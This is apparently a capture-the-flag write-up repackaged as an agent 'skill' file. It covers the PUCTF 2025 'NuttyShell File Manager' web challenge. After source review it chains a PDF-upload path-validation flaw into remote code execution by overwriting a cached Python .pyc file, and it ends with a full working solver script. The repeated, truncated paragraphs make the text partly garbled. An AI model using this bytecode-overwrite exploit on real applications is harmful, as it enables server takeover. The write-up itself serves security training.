---
id: challenge-nuttyshell-file-manager-nuttyshell-ace37e
name: NuttyShell File Manager - NuttyShell 檔案管理員
description: Author: @siunam 5 solves / 496 points Intended difficulty: Medium
category: web
triggers: [nuttyshell file manager - nuttyshell, file_upload, puctf 2025, nuttyshell, file, manager]
tools: [burpsuite, python, file, git, docker]
artifacts: [.txt, .gz, .yml, .pyc]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-cb3cedd5a73d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# NuttyShell File Manager - NuttyShell 檔案管理員

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-cb3cedd5a73d.json` (`TECH-D6094CE19834C633`)
**Source validation:** `imported`

## When to use

- NuttyShell File Manager - NuttyShell 檔案管理員
- file_upload
- PUCTF 2025

## Steps

### 1. Explore Functionalities

Let's try to upload a dummy file: Burp Suite HTTP history: When we click the "Upload" button, it'll send a POST request to / with our selected file (Parameter file). Hmm... It seems like we can only upload PDF file. Let's upload a sample PDF file then: As expected, the file is uploaded. Now, we can try to read the uploaded PDF file: Burp Suite HTTP history: When we click the "Read" button, it'll send a GET request to / with parameter filename. It seems like it just directly output the content wi

```bash
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|17:10:17(HKT)]
└> echo 'foo' > foo.txt
```

**Expected:** output the content without using response header like Content-Disposition.

### 2. Source Code Review

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application is written in Python with Flask web application framework. First off, where's the flag? What's the objective of this challenge? If read app/readflag.c code, we can see that the main function will read and display the flag: This C progra

```bash
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|17:40:50(HKT)]
└> file NuttyShell-File-Manager.tar.gz
NuttyShell-File-Manager.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 430080
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|17:40:52(HKT)]
└> tar -v --extract --file NuttyShell-File-Manager.tar.gz
./
./docker-compose.yml
./app/
./app/src/
./app/src/app.py
./app/src/utils.py
./app/src/templates/
./app/src/templates/index.html
./app/src/static/
./app/src/static/js/
./app/src/static/js/tailwind.es
./app/src/uploads/
./app/src/uploads/foo.txt
./app/Dockerfile
./app/readflag.c
```

**Expected:** [...] COPY ./readflag.c /readflag.c RUN apk update && apk add gcc musl-dev && gcc /readflag.c -o /readflag && chmod 4755 /readflag && rm /readflag.c ... from flask import Flask, flash, request, render_template, make_response [...] app = Flask(__name__) [...] @app.route('/', methods=['GET', 'POST']) def index(): parameters = request.args if request.method == 'GET' and 'filename' not in parameters: return render_template('index.html') if request.method == 'GET' and 'filename' in parameters: return

### 3. Source Code Review (command 2)

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application is written in Python with Flask web application framework. First off, where's the flag? What's the objective of this challenge? If read app/readflag.c code, we can see that the main function will read and display the flag: This C progra

```bash
#include 

int main() {
    FILE *file;
    char line[100];

    file = fopen("/flag.txt", "r");

    if (file == NULL) {
        printf("[-] Error opening the flag file. Please contact admin if this happened in the remote instance during the CTF.\n");
        return 1;
    }

    while (fgets(line, sizeof(line), file)) {
        printf("%s", line);
    }

    fclose(file);

    return 0;
}
```

**Expected:** [...] COPY ./readflag.c /readflag.c RUN apk update && apk add gcc musl-dev && gcc /readflag.c -o /readflag && chmod 4755 /readflag && rm /readflag.c ... from flask import Flask, flash, request, render_template, make_response [...] app = Flask(__name__) [...] @app.route('/', methods=['GET', 'POST']) def index(): parameters = request.args if request.method == 'GET' and 'filename' not in parameters: return render_template('index.html') if request.method == 'GET' and 'filename' in parameters: return

### 4. Source Code Review (command 3)

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application is written in Python with Flask web application framework. First off, where's the flag? What's the objective of this challenge? If read app/readflag.c code, we can see that the main function will read and display the flag: This C progra

```python
def isFilePathValid(filePath):
    absolutePathParts = filePath.parts
    if absolutePathParts[0] != '/' or absolutePathParts[1] != 'app':
        return False
    return True
```

**Expected:** [...] COPY ./readflag.c /readflag.c RUN apk update && apk add gcc musl-dev && gcc /readflag.c -o /readflag && chmod 4755 /readflag && rm /readflag.c ... from flask import Flask, flash, request, render_template, make_response [...] app = Flask(__name__) [...] @app.route('/', methods=['GET', 'POST']) def index(): parameters = request.args if request.method == 'GET' and 'filename' not in parameters: return render_template('index.html') if request.method == 'GET' and 'filename' in parameters: return

### 5. Dirty Arbitrary File Write

After understanding the file upload logic, we can start finding ways to try to upload arbitrary files. Now, can we bypass the check for our file's MIME type? If we take a look at Flask's documentation about the request.files attribute, it's actually a FileStorage object instance from WSGI library Werkzeug. According to Werkzeug documentation about attribute mimetype, it says: "Like content_type, but without parameters (eg, without charset, type etc.) and always lowercase. For example if the cont

**Expected:** def fileUpload(): [...] fileMimeType = file.mimetype [...] if fileMimeType != 'application/pdf' or [...]: [...] ... def fileUpload(): [...] fileContent = file.read() if [...] or PDF_FILE_MAGIC_NUMBER not in fileContent: [...] ... def fileUpload(): [...] parsedFilename = absolutePath.name if not isFilenameValid(parsedFilename): [...] [...]

### 6. Dirty Arbitrary File Read

Well, how about the fileRead function? In this function, it'll validate the file path and the filename just like the fileUpload function by calling function isFilePathValid and isFilenameValid: Unsurprisingly, just like function fileUpload, we can only read files inside directory /app/, as it uses the exact same functions to do validation. After validating our filename using the above flawed validations, the function will read the file's content from the parsed absolute path and return the respo

**Expected:** def fileRead(): filename = request.args['filename'] if len(filename) == 0: flash('Please provide a filename') return render_template('index.html') absolutePath = Path(f'{UPLOAD_FOLDER}{filename}').resolve() if not isFilePathValid(absolutePath): flash('Invalid file path') return render_template('index.html') parsedFilename = absolutePath.name if not isFilenameValid(parsedFilename): flash('Filename contains illegal character(s)') return render_template('index.html') [...] ... def fileRead(): [...]

### 7. Gain RCE By Chaining Those Vulnerabilities

Now, with those dirty AFW and arbitrary file read vulnerability in mind, we need to think about how can we leverage them to gain RCE. If we Google something like "Python dirty arbitrary file write", we should be able to find this Git Book by Jorian Woltjer. In there, we can find some known techniques about dirty AFW to RCE. For example, we can write or overwrite exisiting source code. In Python, we can write .py or .pyc files to execute arbitrary Python code. Unfortunately, we can't write .py fi

```python
print('Hello from foo')
```

**Expected:** [...] # user www-data can only write files into path `/app/uploads` RUN chmod -R 1777 /app && \ chmod -R 755 /app/templates /app/static /app/app.py /app/utils.py ... ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|21:24:53(HKT)] └> docker compose up -d --build [...] [+] Running 3/3 ✔ app Built 0.0s ✔ Network nuttyshell-file-manager_default Created 0.0s ✔ Container nuttyshell-file-manager-app-1 Started 0.2s ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploita

### 8. Gain RCE By Chaining Those Vulnerabilities (command 2)

Now, with those dirty AFW and arbitrary file read vulnerability in mind, we need to think about how can we leverage them to gain RCE. If we Google something like "Python dirty arbitrary file write", we should be able to find this Git Book by Jorian Woltjer. In there, we can find some known techniques about dirty AFW to RCE. For example, we can write or overwrite exisiting source code. In Python, we can write .py or .pyc files to execute arbitrary Python code. Unfortunately, we can't write .py fi

```bash
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|21:20:43(HKT)]
└> python3 -c '__import__("py_compile").compile("foo.py", "foo.pyc")'
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|21:21:04(HKT)]
└> python3 foo.pyc
Hello from foo
```

**Expected:** [...] # user www-data can only write files into path `/app/uploads` RUN chmod -R 1777 /app && \ chmod -R 755 /app/templates /app/static /app/app.py /app/utils.py ... ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|21:24:53(HKT)] └> docker compose up -d --build [...] [+] Running 3/3 ✔ app Built 0.0s ✔ Network nuttyshell-file-manager_default Created 0.0s ✔ Container nuttyshell-file-manager-app-1 Started 0.2s ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploita

### 9. Gain RCE By Chaining Those Vulnerabilities (command 3)

Now, with those dirty AFW and arbitrary file read vulnerability in mind, we need to think about how can we leverage them to gain RCE. If we Google something like "Python dirty arbitrary file write", we should be able to find this Git Book by Jorian Woltjer. In there, we can find some known techniques about dirty AFW to RCE. For example, we can write or overwrite exisiting source code. In Python, we can write .py or .pyc files to execute arbitrary Python code. Unfortunately, we can't write .py fi

```bash
/app $ find /app -type f -name '*.pyc' 2>/dev/null
/app/__pycache__/app.cpython-311.pyc
```

**Expected:** [...] # user www-data can only write files into path `/app/uploads` RUN chmod -R 1777 /app && \ chmod -R 755 /app/templates /app/static /app/app.py /app/utils.py ... ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|21:24:53(HKT)] └> docker compose up -d --build [...] [+] Running 3/3 ✔ app Built 0.0s ✔ Network nuttyshell-file-manager_default Created 0.0s ✔ Container nuttyshell-file-manager-app-1 Started 0.2s ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploita

### 10. Exploitation

Armed with above information and my research about Python dirty AFW to RCE, we can gain RCE via the following steps: 1. Force the application to compile module utils's bytecode file by uploading a dummy file that passes the validations 2. Read the compiled bytecode file 3. Construct our malicious bytecode file by extracting the header section from step 2's bytecode file and append our own marshalled code object 4. Overwrite the compiled bytecode file 5. Execute our written bytecode file by uploa

```python
import requests
import struct
import time
import marshal
from io import BytesIO

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.PDF_MAGIC_NUMBER = b'%PDF-'
        self.BYTECODE_FILE_PATH = '/../__pycache__/utils.cpython-311.pyc'
        self.FIELD_SIZE = 4 # https://nowave.it/python-bytecode-analysis-1.html
        self.RCE_SOURCE_CODE = '__import__("os").system("sh -c /readflag > /app/uploads/flag.txt")'
        self.BYTECODE_FILENAME = '/app/utils.py'
        self.EXFILTRATED_FLAG_FILENAME = 'flag.txt'

    def upload(self, filename, fileContent):
        fileBytes = BytesIO(fileContent)
        file = { 'file': (filename, fileBytes, 'application/pdf') }
        requests.post(self.baseUrl, files=file)

    def readFile(self, filename):
        parameter = { 'filename': filename }
        return requests.get(self.baseUrl, params=parameter).content

    def modifyBytecode(self, bytecode):
        # https://nowave.it/python-bytecode-analysis-1.html
        # all headers MUST match to the original one, otherwise Python will re-compile it again
        headers = bytecode[0:16]
        magicNumber, bitField, modDate, sourceSize = [headers[i:i + self.FIELD_SIZE] for i in range(0, len(headers), self.FIELD_SIZE)]

        modTime = time.asctime(time.localtime(struct.unpack("=L", modDate)[0]))
        unpackedSourceSize = struct.unpack("=L", sourceSize)[0]

        print(f'[*] Magic number: {magicNumber}')
        print(f'[*] Bit field: {bitField}')
        print(f'[*] Modification time: {modTime}')
        print(f'[*] Source size: {unpackedSourceSize}')

        codeObject = compile(self.RCE_SOURCE_CODE, self.BYTECODE_FILENAME, 'exec')
        codeBytes = marshal.dumps(codeObject)

        newBytecode = magicNumber + bitField + modDate + sourceSize + codeBytes + self.PDF_MAGIC_NUMBER
        return newBytecode
    
    def solve(self):
        print('[*] Force compile utils.py bytecode file on the server...')
        dummyFileContent = b'foo' + self.PDF_MAGIC_NUMBER
        self.upload('test.txt', dummyFileContent)

        print('[*] Reading the bytecode file content...')
        bytecode = self.readFile(self.BYTECODE_FILE_PATH)
        print(f'[+] Bytecode file content:\n{bytecode}')

        print('[*] Modifying the bytecode with our own RCE payload...')
        newBytecode = self.modifyBytecode(bytecode)
        print(f'[+] RCE payload:\n{newBytecode}')

        print('[*] Overwriting the original bytecode file with our own RCE payload...')
        self.upload(self.BYTECODE_FILE_PATH, newBytecode)

        print('[*] Executing the overwritten bytecode file...')
        self.upload('test.txt', dummyFileContent)

        # the RCE payload executes binary `/readflag` and outputs the flag to `/app/uploads/flag.txt`.
        # now we can read the flag
        flag = self.readFile(self.EXFILTRATED_FLAG_FILENAME).decode()
        print(f'[+] Flag: {flag}')

if __name__ == '__main__':
    # baseUrl = 'http://localhost:5000/' # for local testing
    baseUrl = 'http://chal.polyuctf.com:41337/'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/NuttyShell-File-Manager)-[2025.04.30|21:45:35(HKT)] └> python3 solve.py [*] Force compile utils.py bytecode file on the server... [*] Reading the bytecode file content... [+] Bytecode file content: b'\xa7\r\r\n\x00\x00\x00\x00Y\xe5\x11h\x84\x00\x00\x00\xe3\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\xf3\x0c\x00\x00\x00\x97\x00d\x00\x84\x00Z\x00d\x01S\x00)\x02c\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\

## Placeholders to review

`PUCTF`, `HKT`, `FILE`, `NULL`, `PDF_MAGIC_NUMBER`, `BYTECODE_FILE_PATH`, `FIELD_SIZE`, `RCE_SOURCE_CODE`, `BYTECODE_FILENAME`, `EXFILTRATED_FLAG_FILENAME`, `MUST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
